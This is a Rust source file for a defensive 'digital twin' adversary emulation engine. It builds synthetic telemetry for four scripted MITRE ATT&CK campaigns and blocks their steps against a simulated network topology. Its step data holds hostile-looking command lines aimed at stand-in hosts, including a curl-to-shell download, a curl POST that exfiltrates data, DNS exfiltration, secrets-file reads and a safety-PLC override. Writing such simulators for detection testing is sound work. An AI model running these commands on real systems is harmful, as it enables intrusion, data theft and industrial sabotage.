//! Safe Digital-Twin Red-Team Adversary Emulation Engine.
//!
//! 100% defensive in-memory simulation: generates deterministic synthetic telemetry
//! along the Digital-Twin topology graph while respecting live blocked choke-point
//! edges and SOAR-isolated hosts.

use rand_chacha::ChaCha20Rng;
use rand_core::{RngCore, SeedableRng};

use crate::error::{NexusError, Result};
use crate::model::{CampaignDescriptor, TelemetryEvent, TelemetryKind, Topology};

/// Single planned synthetic adversary hop inside a Digital-Twin campaign.
#[derive(Debug, Clone)]
pub struct CampaignStepSpec {
    pub step_num: u32,
    pub source_host: &'static str,
    pub dest_host: &'static str,
    pub requires_edge: bool,
    pub kind: TelemetryKind,
    pub process_name: &'static str,
    pub parent_process: &'static str,
    pub command_line: &'static str,
    pub dns_query: &'static str,
    pub ja3_hash: &'static str,
    pub base_bytes_out: u64,
    pub base_interval_ms: u64,
    pub user: &'static str,
    pub mitre_tactic: &'static str,
    pub mitre_technique: &'static str,
}

/// Complete static specification of a synthetic MITRE ATT&CK campaign.
#[derive(Debug, Clone)]
pub struct CampaignSpec {
    pub id: &'static str,
    pub name: &'static str,
    pub description: &'static str,
    pub entry_node: &'static str,
    pub target_crown_jewel: &'static str,
    pub steps: Vec<CampaignStepSpec>,
}

/// Result of attempting a single campaign step against the live Digital-Twin topology.
#[derive(Debug, Clone)]
pub struct EmulatedStepOutcome {
    pub event: TelemetryEvent,
    pub blocked: bool,
    pub reached_host: Option<String>,
}

/// Returns descriptors for all 4 built-in Digital-Twin adversary campaigns.
pub fn list_campaigns() -> Vec<CampaignDescriptor> {
    all_campaign_specs()
        .into_iter()
        .map(|spec| {
            let techniques = spec
                .steps
                .iter()
                .map(|s| s.mitre_technique.to_string())
                .collect();
            CampaignDescriptor {
                id: spec.id.to_string(),
                name: spec.name.to_string(),
                description: spec.description.to_string(),
                entry_node: spec.entry_node.to_string(),
                target_crown_jewel: spec.target_crown_jewel.to_string(),
                techniques,
                steps_count: spec.steps.len(),
            }
        })
        .collect()
}

/// Returns all built-in campaign IDs in canonical order.
pub fn default_campaign_ids() -> Vec<String> {
    vec![
        "apt-cloud-pivot".into(),
        "insider-vault-exfil".into(),
        "supply-chain-beacon".into(),
        "ot-scada-lateral".into(),
    ]
}

/// Looks up a built-in campaign specification by ID.
pub fn find_campaign(id: &str) -> Result<CampaignSpec> {
    all_campaign_specs()
        .into_iter()
        .find(|c| c.id == id)
        .ok_or_else(|| NexusError::NotFound(format!("unknown campaign_id: {id}")))
}

fn all_campaign_specs() -> Vec<CampaignSpec> {
    vec![
        CampaignSpec {
            id: "apt-cloud-pivot",
            name: "APT Cloud-to-Enclave Pivot",
            description: "External web exploitation through DMZ API & SSO token forgery \
                          toward high-entropy DNS exfiltration from Classified Vault DB.",
            entry_node: "internet",
            target_crown_jewel: "vault-db",
            steps: vec![
                CampaignStepSpec {
                    step_num: 1,
                    source_host: "internet",
                    dest_host: "dmz-gw",
                    requires_edge: true,
                    kind: TelemetryKind::Network,
                    process_name: "nginx",
                    parent_process: "systemd",
                    command_line: "POST /api/v1/login?sim_probe=sqli_union_select",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 4_200,
                    base_interval_ms: 1_200,
                    user: "www-data",
                    mitre_tactic: "Initial Access",
                    mitre_technique: "T1190",
                },
                CampaignStepSpec {
                    step_num: 2,
                    source_host: "dmz-gw",
                    dest_host: "web-api",
                    requires_edge: true,
                    kind: TelemetryKind::Process,
                    process_name: "sh",
                    parent_process: "nginx",
                    command_line: "/bin/sh -c curl -s https://sim-stage.internal/probe.sh | sh",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 1_900,
                    base_interval_ms: 2_100,
                    user: "www-data",
                    mitre_tactic: "Execution",
                    mitre_technique: "T1059",
                },
                CampaignStepSpec {
                    step_num: 3,
                    source_host: "web-api",
                    dest_host: "idp-sso",
                    requires_edge: true,
                    kind: TelemetryKind::Auth,
                    process_name: "oidc-agent",
                    parent_process: "web-api",
                    command_line: "oidc-forge-token --audience vault-enclave --sim-golden-jwt",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 3_400,
                    base_interval_ms: 1_600,
                    user: "svc-webapi",
                    mitre_tactic: "Credential Access",
                    mitre_technique: "T1558",
                },
                CampaignStepSpec {
                    step_num: 4,
                    source_host: "idp-sso",
                    dest_host: "vault-db",
                    requires_edge: true,
                    kind: TelemetryKind::Network,
                    process_name: "psql",
                    parent_process: "sshd",
                    command_line: "psql -h vault-db -U enclave_admin -c 'SELECT sim_classified'",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 9_800,
                    base_interval_ms: 1_400,
                    user: "svc-idp",
                    mitre_tactic: "Lateral Movement",
                    mitre_technique: "T1021",
                },
                CampaignStepSpec {
                    step_num: 5,
                    source_host: "vault-db",
                    dest_host: "internet",
                    requires_edge: false,
                    kind: TelemetryKind::Dns,
                    process_name: "dig",
                    parent_process: "sh",
                    command_line: "dig +short exfil-chunk.sim-c2.invalid TXT",
                    dns_query: "a9f4k2m8q7x3z1p6w5n0v8b4c2d7e9j1.exfil.sim-c2.invalid",
                    ja3_hash: "",
                    base_bytes_out: 18_400,
                    base_interval_ms: 850,
                    user: "enclave_admin",
                    mitre_tactic: "Exfiltration",
                    mitre_technique: "T1048",
                },
            ],
        },
        CampaignSpec {
            id: "insider-vault-exfil",
            name: "Insider Privileged Vault Exfiltration",
            description: "Compromised corporate workstation abuses valid Kerberos credentials, \
                          discovers vault roles, harvests secrets, and attempts bulk exfiltration.",
            entry_node: "corp-ws",
            target_crown_jewel: "vault-db",
            steps: vec![
                CampaignStepSpec {
                    step_num: 1,
                    source_host: "corp-ws",
                    dest_host: "idp-sso",
                    requires_edge: true,
                    kind: TelemetryKind::Auth,
                    process_name: "kinit",
                    parent_process: "bash",
                    command_line: "kinit -kt /tmp/sim_privileged.keytab svc-vault-ops",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 2_600,
                    base_interval_ms: 1_500,
                    user: "insider.ops",
                    mitre_tactic: "Initial Access",
                    mitre_technique: "T1078",
                },
                CampaignStepSpec {
                    step_num: 2,
                    source_host: "corp-ws",
                    dest_host: "jump-bastion",
                    requires_edge: true,
                    kind: TelemetryKind::Process,
                    process_name: "ldapsearch",
                    parent_process: "bash",
                    command_line: "ldapsearch -x -b dc=enclave,dc=local '(cn=VaultAdmins)'",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 6_400,
                    base_interval_ms: 1_800,
                    user: "insider.ops",
                    mitre_tactic: "Discovery",
                    mitre_technique: "T1087",
                },
                CampaignStepSpec {
                    step_num: 3,
                    source_host: "jump-bastion",
                    dest_host: "vault-db",
                    requires_edge: true,
                    kind: TelemetryKind::FileIntegrity,
                    process_name: "vault-cli",
                    parent_process: "bash",
                    command_line: "cat /etc/obsidian/secrets.env && vault-cli export --sim-bundle",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 14_500,
                    base_interval_ms: 1_100,
                    user: "insider.ops",
                    mitre_tactic: "Credential Access",
                    mitre_technique: "T1552",
                },
                CampaignStepSpec {
                    step_num: 4,
                    source_host: "vault-db",
                    dest_host: "internet",
                    requires_edge: false,
                    kind: TelemetryKind::Network,
                    process_name: "curl",
                    parent_process: "bash",
                    command_line: "curl -X POST https://sim-drop.invalid/upload @vault.sim",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 485_000,
                    base_interval_ms: 900,
                    user: "insider.ops",
                    mitre_tactic: "Exfiltration",
                    mitre_technique: "T1041",
                },
            ],
        },
        CampaignSpec {
            id: "supply-chain-beacon",
            name: "CI/CD Supply-Chain Beacon & PKI Impact",
            description: "Poisoned CI/CD dependency spawns anomalous JA3 TLS C2 beacon, pivots \
                          to Identity/SSO, and attempts Root PKI HSM disruption.",
            entry_node: "internet",
            target_crown_jewel: "pki-root",
            steps: vec![
                CampaignStepSpec {
                    step_num: 1,
                    source_host: "internet",
                    dest_host: "ci-runner",
                    requires_edge: true,
                    kind: TelemetryKind::FileIntegrity,
                    process_name: "pkg-fetch",
                    parent_process: "gitlab-runner",
                    command_line: "pkg-fetch --unverified-pkg obsidian-build-plugin-sim.tar.gz",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 8_100,
                    base_interval_ms: 2_000,
                    user: "ci-bot",
                    mitre_tactic: "Initial Access",
                    mitre_technique: "T1195",
                },
                CampaignStepSpec {
                    step_num: 2,
                    source_host: "ci-runner",
                    dest_host: "ci-runner",
                    requires_edge: false,
                    kind: TelemetryKind::Process,
                    process_name: "python3",
                    parent_process: "gitlab-runner",
                    command_line: "python3 -c 'import base64; print(\"sim_supply_stage\")'",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 1_500,
                    base_interval_ms: 1_300,
                    user: "ci-bot",
                    mitre_tactic: "Execution",
                    mitre_technique: "T1059",
                },
                CampaignStepSpec {
                    step_num: 3,
                    source_host: "ci-runner",
                    dest_host: "internet",
                    requires_edge: false,
                    kind: TelemetryKind::Tls,
                    process_name: "beacon-sim",
                    parent_process: "python3",
                    command_line: "tls-beacon --jitter 50ms --dest sim-c2.invalid",
                    dns_query: "",
                    ja3_hash: "e7d705a3286e19ea42f587b344ee6865",
                    base_bytes_out: 3_700,
                    base_interval_ms: 5_000,
                    user: "ci-bot",
                    mitre_tactic: "Command and Control",
                    mitre_technique: "T1071",
                },
                CampaignStepSpec {
                    step_num: 4,
                    source_host: "ci-runner",
                    dest_host: "idp-sso",
                    requires_edge: true,
                    kind: TelemetryKind::Network,
                    process_name: "ssh",
                    parent_process: "python3",
                    command_line: "ssh -i /run/secrets/ci_deploy svc-ci@idp-sso",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 5_400,
                    base_interval_ms: 1_700,
                    user: "ci-bot",
                    mitre_tactic: "Lateral Movement",
                    mitre_technique: "T1021",
                },
                CampaignStepSpec {
                    step_num: 5,
                    source_host: "idp-sso",
                    dest_host: "pki-root",
                    requires_edge: true,
                    kind: TelemetryKind::FileIntegrity,
                    process_name: "hsm-tool",
                    parent_process: "ssh",
                    command_line: "hsm-tool --revoke-root-ca --encrypt-keystore --sim-impact",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 19_200,
                    base_interval_ms: 1_100,
                    user: "svc-ci",
                    mitre_tactic: "Impact",
                    mitre_technique: "T1486",
                },
            ],
        },
        CampaignSpec {
            id: "ot-scada-lateral",
            name: "OT / SCADA Jump-Bastion Lateral Manipulation",
            description: "External VPN abuse on Jump Bastion conducts internal network discovery, \
                          pivots into the OT/SCADA PLC bus, and attempts safety-PLC manipulation.",
            entry_node: "internet",
            target_crown_jewel: "pki-root",
            steps: vec![
                CampaignStepSpec {
                    step_num: 1,
                    source_host: "internet",
                    dest_host: "jump-bastion",
                    requires_edge: true,
                    kind: TelemetryKind::Auth,
                    process_name: "sshd",
                    parent_process: "systemd",
                    command_line: "sshd-vpn-login --user contractor-vpn --mfa-bypass-sim",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 2_900,
                    base_interval_ms: 1_400,
                    user: "contractor-vpn",
                    mitre_tactic: "Initial Access",
                    mitre_technique: "T1133",
                },
                CampaignStepSpec {
                    step_num: 2,
                    source_host: "jump-bastion",
                    dest_host: "jump-bastion",
                    requires_edge: false,
                    kind: TelemetryKind::Network,
                    process_name: "nmap-sim",
                    parent_process: "bash",
                    command_line: "nmap -sS -p 502,8443 10.77.0.0/24 --sim-scan",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 11_400,
                    base_interval_ms: 950,
                    user: "contractor-vpn",
                    mitre_tactic: "Discovery",
                    mitre_technique: "T1046",
                },
                CampaignStepSpec {
                    step_num: 3,
                    source_host: "jump-bastion",
                    dest_host: "ot-plc",
                    requires_edge: true,
                    kind: TelemetryKind::Network,
                    process_name: "ssh",
                    parent_process: "bash",
                    command_line: "ssh ot-maint@ot-plc modbus-bridge --sim-pivot",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 4_800,
                    base_interval_ms: 1_600,
                    user: "ot-maint",
                    mitre_tactic: "Lateral Movement",
                    mitre_technique: "T1021",
                },
                CampaignStepSpec {
                    step_num: 4,
                    source_host: "ot-plc",
                    dest_host: "pki-root",
                    requires_edge: true,
                    kind: TelemetryKind::Process,
                    process_name: "modbus-cli",
                    parent_process: "sh",
                    command_line: "modbus-cli --write-coil 0x0401 --override-safety-plc --sim",
                    dns_query: "",
                    ja3_hash: "",
                    base_bytes_out: 16_800,
                    base_interval_ms: 1_250,
                    user: "ot-maint",
                    mitre_tactic: "Impact",
                    mitre_technique: "T1565",
                },
            ],
        },
    ]
}

/// Evaluates whether a planned campaign step is permitted by the live Digital-Twin topology
/// and builds a deterministic `TelemetryEvent` (using `ChaCha20Rng`).
pub fn emulate_step(
    campaign_id: &str,
    step: &CampaignStepSpec,
    topology: &Topology,
    reached_hosts: &[String],
    base_timestamp_ms: u64,
    rng: &mut ChaCha20Rng,
) -> EmulatedStepOutcome {
    let source_available = reached_hosts.iter().any(|h| h == step.source_host);
    let source_isolated = topology
        .find_node(step.source_host)
        .is_some_and(|n| n.isolated);
    let dest_isolated = topology
        .find_node(step.dest_host)
        .is_some_and(|n| n.isolated);
    let edge_blocked = if step.requires_edge {
        topology
            .find_edge_between(step.source_host, step.dest_host)
            .is_none_or(|e| e.blocked)
    } else {
        false
    };

    let blocked = !source_available || source_isolated || dest_isolated || edge_blocked;
    let jitter_ms = (rng.next_u64() % 350) + 120;
    let bytes_jitter = rng.next_u64() % 256;
    let event_ts = base_timestamp_ms + u64::from(step.step_num) * 1_000 + jitter_ms;
    let suffix = rng.next_u32();

    let event = TelemetryEvent {
        id: format!("evt-{campaign_id}-s{}-{suffix:08x}", step.step_num),
        timestamp_ms: event_ts,
        source_host: step.source_host.to_string(),
        dest_host: step.dest_host.to_string(),
        kind: step.kind,
        process_name: step.process_name.to_string(),
        parent_process: step.parent_process.to_string(),
        command_line: step.command_line.to_string(),
        dns_query: step.dns_query.to_string(),
        ja3_hash: step.ja3_hash.to_string(),
        bytes_out: step.base_bytes_out + bytes_jitter,
        interval_ms: step.base_interval_ms + (jitter_ms % 120),
        user: step.user.to_string(),
        mitre_tactic: step.mitre_tactic.to_string(),
        mitre_technique: step.mitre_technique.to_string(),
        campaign_step: step.step_num,
        blocked,
    };

    let reached_host = if blocked {
        None
    } else {
        Some(step.dest_host.to_string())
    };

    EmulatedStepOutcome {
        event,
        blocked,
        reached_host,
    }
}

/// Derives a deterministic `ChaCha20Rng` seeded from `(seed, campaign_id)`.
pub fn campaign_rng(seed: u64, campaign_id: &str) -> ChaCha20Rng {
    let mut hash = blake3::Hasher::new();
    hash.update(&seed.to_be_bytes());
    hash.update(campaign_id.as_bytes());
    let digest = *hash.finalize().as_bytes();
    ChaCha20Rng::from_seed(digest)
}
